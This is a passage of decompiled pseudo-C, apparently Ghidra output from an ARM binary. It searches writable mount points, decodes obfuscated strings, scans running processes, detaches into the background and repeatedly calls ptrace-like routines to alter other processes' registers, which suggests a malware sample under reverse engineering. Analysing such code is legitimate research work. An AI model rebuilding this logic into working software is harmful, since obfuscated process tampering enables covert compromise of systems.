    cVar14 = puVar26[1];
    pcVar28 = puVar26 + 1;
    if (cVar14 != '\0') {
      cVar14 = '\x01';
    }
    if (0xf < iVar5) {
      cVar14 = '\0';
    }
    if (cVar14 == '\0') break;
LAB_00024ab4:
    puVar26 = (undefined1 *)FUN_0004adec(pcVar28,10);
    iVar24 = DAT_0002504c;
    if (puVar26 == (undefined1 *)0x0) {
      local_2230[0] = '\0';
      local_21d0[0] = '\0';
      local_2358[0] = '\0';
      local_20d8 = (undefined4 *)((uint)local_20d8._1_3_ << 8);
      iVar24 = FUN_0004a23c(pcVar28,iVar3,local_2230,local_21d0,local_2358,&local_20d8);
      if ((((iVar24 != 4) || ((char)local_20d8 != 'r')) || (local_20d8._1_1_ != 'w')) ||
         (local_21d0[0] != '/')) break;
LAB_00025628:
      if (local_2358[0] != '\0') {
        iVar24 = FUN_0004a214(local_2338,0x28,iVar2,local_2358);
        if ((0 < iVar24) && (iVar24 = FUN_0004b5cc(&local_2290,local_2338), iVar24 != 0)) {
          if (iVar5 < 1) {
            iVar24 = 0;
LAB_00025788:
            if (iVar5 != iVar24) goto LAB_00025634;
          }
          else {
            iVar6 = DAT_000250e8 + 0x25748;
            iVar24 = 0;
            do {
              iVar7 = FUN_0004aee4(iVar6,local_21d0);
              if (iVar7 == 0) goto LAB_00025788;
              iVar24 = iVar24 + 1;
              iVar6 = iVar6 + 0x60;
            } while (iVar24 != iVar5);
          }
          iVar24 = iVar5 * 0x60;
          iVar5 = iVar5 + 1;
          FUN_0004a214(iVar24 + DAT_000250ec + 0x257b0,0x60,iVar4,local_21d0);
        }
      }
LAB_00025634:
      if (puVar26 == (undefined1 *)0x0) break;
    }
    else {
      *puVar26 = 0;
      local_2230[0] = '\0';
      local_21d0[0] = '\0';
      local_2358[0] = '\0';
      local_20d8 = (undefined4 *)((uint)local_20d8._1_3_ << 8);
      iVar24 = FUN_0004a23c(pcVar28,iVar24 + 0x24a70,local_2230,local_21d0,local_2358,&local_20d8);
      if (((iVar24 == 4) && ((char)local_20d8 == 'r')) &&
         ((local_20d8._1_1_ == 'w' && (local_21d0[0] == '/')))) goto LAB_00025628;
    }
  }
  if (0 < iVar5) {
    iVar2 = DAT_00025050 + 0x24b3c;
    iVar3 = 0;
    do {
      iVar4 = FUN_0004986c(iVar2,&local_20d8);
      if (((iVar4 == 0) && ((local_20c8 & 0xf000) == 0x4000)) &&
         ((iVar4 = FUN_000208cc(iVar2), iVar4 != 0 &&
          (iVar4 = FUN_000215f4(iVar2,local_2398,&local_1040,local_2040), iVar4 != 0))))
      goto LAB_00024ba0;
      iVar3 = iVar3 + 1;
      iVar2 = iVar2 + 0x60;
    } while (iVar3 != iVar5);
  }
LAB_0002565c:
  do {
    ppuVar20 = ppuVar10 + 1;
    puVar23 = *ppuVar10;
    iVar3 = FUN_0004986c(puVar23,&local_20d8);
    if ((((iVar3 == 0) && ((local_20c8 & 0xf000) == 0x4000)) &&
        (iVar3 = FUN_000208cc(puVar23), iVar3 != 0)) &&
       (iVar3 = FUN_000215f4(puVar23,local_2398,&local_1040,local_2040), iVar3 != 0))
    goto LAB_00024ba0;
    ppuVar10 = ppuVar20;
  } while (ppuVar20 != &local_2290);
  local_2040[0] = '\0';
LAB_00024bac:
  FUN_0002317c();
  iVar4 = DAT_00025144;
  iVar2 = DAT_00025140;
  iVar3 = DAT_0002513c;
  uVar16 = DAT_00025060;
  pbVar27 = (byte *)(DAT_00025054 + 0x24bbf);
  pcVar28 = (char *)(DAT_00025058 + 0x24bc3);
  uVar8 = DAT_0002505c;
  do {
    uVar12 = iVar4 * (uVar8 + iVar2 + (uVar8 + iVar2 >> 0xd));
    pbVar27 = pbVar27 + 1;
    uVar25 = uVar12 + (uVar12 >> 0x11) & 7;
    uVar12 = iVar4 * (uVar8 + (uVar8 >> 0xd));
    uVar8 = uVar8 + iVar3;
    pcVar28 = pcVar28 + 1;
    *pcVar28 = (*pbVar27 << (8 - uVar25 & 0xff) | *pbVar27 >> uVar25) -
               ((char)uVar12 + (char)(uVar12 >> 0x11));
  } while (uVar8 != uVar16);
  pcVar28 = (char *)(DAT_00025064 + 0x24c34);
  *(undefined1 *)(DAT_00025064 + 0x24d72) = 0;
  cVar14 = *pcVar28;
  while (cVar14 != '\0') {
    FUN_0004db00(pcVar28);
    iVar3 = FUN_0004b000(pcVar28);
    pcVar28 = pcVar28 + iVar3 + 1;
    cVar14 = *pcVar28;
  }
  local_216c._2_2_ = (short)((uint)local_216c >> 0x10);
  iVar3 = FUN_0004c0b8(&local_1040,0,DAT_00025068 + 0x24c70);
  if (iVar3 == 0) {
    FUN_0004c668(local_1040);
  }
  local_22d0 = DAT_0002506c;
  local_22cc = DAT_00025070;
  local_22c8 = CONCAT22(local_22c8._2_2_,0x6c);
  local_228c = DAT_00025074;
  local_20d4 = DAT_00025074;
  local_2288 = DAT_00025074 + -0x3830f643;
  local_2290 = DAT_00025078;
  local_2170 = DAT_000250b4;
  local_20d8 = DAT_00025078;
  local_20ca = 0;
  local_2284 = (undefined2)DAT_0002507c;
  local_2282 = 0;
  local_216c = CONCAT22(local_216c._2_2_,99);
  local_20d0 = local_2288;
  local_20cc = local_2284;
  iVar3 = FUN_00043918(&local_2170);
  if (iVar3 == 0) {
LAB_00024d88:
    iVar3 = FUN_00048f40();
    if (iVar3 == 0) {
      FUN_0004936c(0x11,0);
      iVar3 = FUN_00043e78(&local_22d0,2);
      if (-1 < iVar3) {
        FUN_0004d850(iVar3,0);
        FUN_0004d850(iVar3,1);
        FUN_0004d850(iVar3,2);
        if (2 < iVar3) {
          FUN_0004d814(iVar3);
        }
      }
      iVar3 = 3;
      do {
        iVar2 = iVar3 + 1;
        FUN_0004d814(iVar3);
        iVar3 = iVar2;
      } while (iVar2 != 0x100);
      uVar16 = 0;
      FUN_0004404c(0xf,&local_2290,0,0,0);
      do {
        if (DAT_00025080 < uVar16) {
          if ((uVar16 * DAT_00025104 >> 2 | uVar16 * DAT_00025104 * 0x40000000) < DAT_00025100) {
            FUN_00021d54();
          }
LAB_000258ac:
          if ((((uVar16 * DAT_00025104 >> 4 | uVar16 * DAT_00025104 * 0x10000000) < DAT_00025108) &&
              (*(int *)(DAT_0002510c + 0x258cc) == 0)) &&
             ((*(char *)(DAT_00025110 + 0x258e4) != '\0' &&
              (*(char *)(DAT_00025110 + 0x278e4) != '\0')))) {
            iVar3 = FUN_0004986c(DAT_00025110 + 0x258e4,&local_2170);
            pcVar28 = local_2230;
            uVar8 = DAT_00025118;
            pbVar27 = (byte *)(DAT_00025114 + 0x25914);
            do {
              uVar12 = (uVar8 + DAT_00025140 + (uVar8 + DAT_00025140 >> 0xd)) * DAT_00025144;
              uVar12 = uVar12 + (uVar12 >> 0x11) & 7;
              uVar25 = (uVar8 + (uVar8 >> 0xd)) * DAT_00025144;
              uVar8 = uVar8 + 0x85ebca6b;
              *pcVar28 = (*pbVar27 << (8 - uVar12 & 0xff) | *pbVar27 >> uVar12) -
                         ((char)uVar25 + (char)(uVar25 >> 0x11));
              pcVar28 = pcVar28 + 1;
              pbVar27 = pbVar27 + 1;
            } while (uVar8 != DAT_0002511c);
            local_2222 = 0;
            uVar12 = FUN_0004986c(local_2230,&local_20d8);
            uVar8 = DAT_00025128;
            if (uVar12 == 0 || iVar3 == 0) {
              pbVar27 = (byte *)(DAT_00025120 + 0x259c8);
              pcVar28 = local_2338;
              uVar25 = DAT_00025124;
              do {
                uVar29 = (uVar25 + DAT_00025140 + (uVar25 + DAT_00025140 >> 0xd)) * DAT_00025144;
                uVar29 = uVar29 + (uVar29 >> 0x11) & 7;
                uVar19 = (uVar25 + (uVar25 >> 0xd)) * DAT_00025144;
                uVar25 = uVar25 + 0x85ebca6b;
                *pcVar28 = (*pbVar27 << (8 - uVar29 & 0xff) | *pbVar27 >> uVar29) -
                           ((char)uVar19 + (char)(uVar19 >> 0x11));
                pbVar27 = pbVar27 + 1;
                pcVar28 = pcVar28 + 1;
              } while (uVar25 != uVar8);
              local_2333 = 0;
              iVar4 = FUN_00043918(local_2338);
              iVar2 = DAT_0002512c;
              if (iVar4 != 0) {
                pcVar28 = local_21d0;
LAB_00025a58:
                iVar5 = FUN_00043960(iVar4);
                if (iVar5 == 0) {
                  FUN_000438f4(iVar4);
                  iVar3 = FUN_00048f40();
                  if (iVar3 != 0) goto LAB_00024e2c;
                  FUN_0004da24();
                  ppuVar10 = &local_1040;
                  uVar8 = DAT_00025134;
                  pbVar27 = (byte *)(DAT_00025130 + 0x25c24);
                  do {
                    uVar12 = DAT_00025144 * (uVar8 + DAT_00025140 + (uVar8 + DAT_00025140 >> 0xd));
                    bVar1 = *pbVar27;
                    pcVar28 = (char *)(uint)bVar1;
                    uVar12 = uVar12 + (uVar12 >> 0x11) & 7;
                    uVar25 = DAT_00025144 * (uVar8 + (uVar8 >> 0xd));
                    uVar8 = uVar8 + DAT_0002513c;
                    iVar3 = uVar25 + (uVar25 >> 0x11);
                    *(byte *)ppuVar10 =
                         (bVar1 << (8 - uVar12 & 0xff) | bVar1 >> uVar12) - (char)iVar3;
                    ppuVar10 = (undefined4 **)((int)ppuVar10 + 1);
                    pbVar27 = pbVar27 + 1;
                  } while (uVar8 != DAT_00025138);
                  local_1037 = 0;
                  iVar4 = FUN_00043e78(&local_1040,2);
                  if (-1 < iVar4) {
                    FUN_0004d850(iVar4,0);
                    FUN_0004d850(iVar4,1);
                    FUN_0004d850(iVar4,2);
                    if (2 < iVar4) {
                      FUN_0004d814(iVar4);
                    }
                  }
                  FUN_00048e7c(DAT_00025148 + 0x25ca4,DAT_00025148 + 0x25ca4,DAT_00025148 + 0x27ca4,
                               0);
                  FUN_0004d80c(1);
                  puVar23 = extraout_r2;
                  iVar5 = extraout_r3;
                  uVar12 = uVar16;
LAB_00025cb8:
                  if (local_fdc == local_210c && local_fe0 == local_2110) goto LAB_00025cd4;
LAB_00025adc:
                  if (uVar12 != 0) goto LAB_00025a58;
                }
                else {
                  if (9 < *(byte *)(iVar5 + 0x13) - 0x30) goto LAB_00025a58;
                  iVar5 = FUN_0004a484(iVar5 + 0x13);
                  iVar24 = FUN_0004d8b4();
                  if (iVar5 == iVar24) goto LAB_00025a58;
                  FUN_0004a214(pcVar28,0x40,*(undefined4 *)(iVar2 + 0x25a70),iVar5);
                  iVar5 = FUN_0004986c(pcVar28,&local_1040);
                  if (iVar5 != 0) goto LAB_00025a58;
                  puVar23 = local_1040;
                  iVar5 = iStack_103c;
                  if (iVar3 == 0) {
                    if (local_216c == iStack_103c && local_2170 == local_1040) goto LAB_00025cb8;
                    goto LAB_00025adc;
                  }
                }
                if ((local_20d4 != iVar5 || local_20d8 != puVar23) ||
                   (local_fdc != local_2074 || local_fe0 != local_2078)) goto LAB_00025a58;
LAB_00025cd4:
                FUN_000438f4(iVar4);
              }
            }
          }
        }
        else {
          uVar8 = uVar16 * (DAT_00025080 + 0x962fb1f4);
          if ((uVar8 >> 2 | uVar8 * 0x40000000) <= DAT_00025084) {
            FUN_00021d54();
          }
          if (uVar16 != 0) goto LAB_000258ac;
        }
LAB_00024e2c:
        uVar16 = uVar16 + 1;
        iVar2 = DAT_00025088 + 0x24e44;
        piVar11 = (int *)(DAT_0002508c + 0x24e48);
        iVar3 = DAT_00025090 + 0x24e50;
LAB_00024e58:
        iVar4 = FUN_000490c8(0xffffffff,&local_20d8,1);
        if (0 < iVar4) {
          iVar5 = *piVar11;
          if (0 < iVar5) {
            iVar24 = 0;
            do {
              if (*(int *)(iVar3 + iVar24 * 0x10) == iVar4) {
                if ((((uint)local_20d8 & 0x7f) == 0) || (((uint)local_20d8 & 0xffff) - 1 < 0xff)) {
                  if (iVar24 < iVar5) {
                    puVar23 = (undefined4 *)(iVar2 + (iVar5 + -1) * 0x10);
                    *(int *)(DAT_000250f4 + 0x257f0) = iVar5 + -1;
                    uVar9 = puVar23[1];
                    uVar13 = puVar23[2];
                    uVar17 = puVar23[3];
                    puVar18 = (undefined4 *)(iVar2 + iVar24 * 0x10);
                    *puVar18 = *puVar23;
                    puVar18[1] = uVar9;
                    puVar18[2] = uVar13;
                    puVar18[3] = uVar17;
                  }
                }
                else if (0x7f00 < (short)(((uint)local_20d8 & 0xffff) * 0x10001 >> 8)) {
                  iVar5 = iVar3 + iVar24 * 0x10;
                  uVar8 = (int)local_20d8 >> 8 & 0xff;
                  if (*(int *)(iVar5 + 0xc) == 0) {
                    FUN_00044084(0x4200,iVar4,0,1);
                    *(undefined4 *)(iVar5 + 0xc) = 1;
                  }
                  if (uVar8 == 0x85) {
                    iVar5 = DAT_000250f8 + 0x25830 + iVar24 * 0x10;
                    if (*(int *)(iVar5 + 4) == 0) {
                      *(undefined4 *)(iVar5 + 4) = 1;
                      iVar5 = FUN_00044084(0xc,iVar4,0,&local_1040);
                      uVar8 = 0;
                      if ((-1 < iVar5) && (local_1024 == 0x58)) {
                        local_1024 = 0x14;
                        uVar8 = FUN_00044084(0xd,iVar4,0,&local_1040);
                        uVar8 = ~uVar8 >> 0x1f;
                      }
                    }
                    else {
                      *(undefined4 *)(iVar5 + 4) = 0;
                      if ((*(int *)(iVar5 + 8) != 0) &&
                         (iVar5 = FUN_00044084(0xc,iVar4,0,&local_1040), iVar5 == 0)) {
                        local_1040 = (undefined4 *)0xffffffff;
                        FUN_00044084(0xd,iVar4,0,&local_1040);
                      }
                      uVar8 = 0;
                    }
                    *(uint *)(DAT_000250fc + iVar24 * 0x10 + 0x25888) = uVar8;
                    FUN_00044084(0x18,iVar4,0);
                  }
                  else if (uVar8 == 5) {
                    FUN_00044084(0x18,iVar4,0);
                  }
                  else {
                    if (uVar8 == 0x13) {
                      uVar8 = 0;
                    }
                    FUN_00044084(0x18,iVar4,0,uVar8);
                  }
                }
                break;
              }
              iVar24 = iVar24 + 1;
            } while (iVar24 != iVar5);
          }
          goto LAB_00024e58;
        }
        FUN_0004db14(DAT_000250f0);
      } while( true );
    }
  }
  else {
    do {
      iVar2 = FUN_00043960(iVar3);
      if (iVar2 == 0) {
        FUN_000438f4(iVar3);
        goto LAB_00024d88;
      }
    } while ((((9 < *(byte *)(iVar2 + 0x13) - 0x30) ||
              (iVar2 = FUN_0004a484(iVar2 + 0x13), iVar2 < 2)) ||
             (iVar4 = FUN_0004d8b4(), iVar2 == iVar4)) ||
            ((iVar2 = FUN_00020c1c(iVar2,&local_1040), iVar2 != 0 ||
             (iVar2 = FUN_0004aee4(&local_1040,&local_20d8), iVar2 != 0))));
    FUN_000438f4(iVar3);
  }
  return;
}

